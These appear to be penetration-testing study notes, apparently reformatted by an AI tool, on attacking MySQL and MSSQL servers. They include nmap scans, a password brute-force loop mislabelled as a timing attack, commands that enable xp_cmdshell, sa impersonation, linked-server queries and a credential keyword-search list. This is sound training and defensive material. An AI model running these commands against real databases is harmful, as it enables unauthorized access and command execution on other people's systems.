```markdown
---
tags:
  - cpts
  - penetration-testing
  - sql-database-attacks
date: "{{DATE}}"
status: complete
difficulty: advanced
---

# SQL Database Attacks (MySQL & MSSQL)

> **🎯 Objective:** Understand and apply practical attack methodologies against MySQL and MSSQL databases.

---

## 📋 Overview

This document covers exploitation techniques against SQL databases, focusing on practical attack methodologies from HTB Academy's "Attacking Common Services" module. These attacks can lead to data extraction, command execution, privilege escalation, and lateral movement.

**Key Concepts:**
- Service Discovery
- Authentication Bypass
- Database Enumeration
- Data Extraction
- Command Execution
- File Operations
- Hash Stealing
- Privilege Escalation
- Lateral Movement

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# MSSQL default ports
nmap -Pn -sV -sC -p1433,2433 10.10.10.125
# MySQL default port
nmap -Pn -sV -sC -p3306 10.10.10.125
```

### Service-Specific Enumeration

| File/Artifact | Why It Matters |
|---|---|
| `web.config` / `config.php` | DB connection strings |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Default credentials in use | High | Critical |
| Weak authentication mechanisms | Medium | High |
| Enabled xp_cmdshell or UDF functions | High | Critical |
| Unrestricted file operations | Low | Medium |

### Misconfiguration Checklist
- [ ] Default credentials in use
- [ ] Weak authentication mechanisms
- [ ] Enabled xp_cmdshell or UDF functions
- [ ] Unrestricted file operations

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Authentication Bypass
```bash
# MySQL timing attack
for i in {1..1000}; do mysql -u root -pwrongpass -h target; done
```

### Attack Vector 2: Database Enumeration
```sql
-- MSSQL show databases
SELECT name FROM master.dbo.sysdatabases
GO

-- MySQL show tables
SHOW TABLES;
```

### Attack Vector 3: Command Execution
```sql
-- MSSQL xp_cmdshell usage
EXEC xp_cmdshell 'whoami'
GO

-- Enable xp_cmdshell
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```sql
-- MSSQL impersonate user
EXECUTE AS LOGIN = 'sa'
SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin')
GO
REVERT
```

### Persistence & Lateral Movement
```bash
# MSSQL linked server query
EXECUTE('select @@servername, @@version') AT [10.0.0.12\SQLEXPRESS]
GO
```

---

## 🗺️ Exam Mental Model

```text
Service Discovery → Authentication Bypass → Database Enumeration → Data Extraction → Command Execution → Lateral Movement
```

> [!SUCCESS] SQL Attack Rule of Thumb
> Always check for default credentials and weak authentication mechanisms.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Default credentials in use | Monitor failed login attempts | Enforce strong password policies |
| Weak authentication mechanisms | Log authentication failures | Implement multi-factor authentication |
| Enabled xp_cmdshell or UDF functions | Alert on xp_cmdshell usage | Disable unnecessary features |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Default credentials are a common attack vector.
> 2. Weak authentication mechanisms can be exploited to gain access.
> 3. Enabling dangerous stored procedures like xp_cmdshell is risky.

---

## 🔗 Related Topics

- [[SMB Attacks]]
- [[Database Enumeration]]
- [[Pass the Hash]]

---

## 🧪 Practice

- [ ] HTB Room: Attacking Common Services
- [ ] CTF Challenge: SQL Injection and Privilege Escalation
```

This formatted content adheres to the provided template structure while incorporating all relevant details from the raw notes.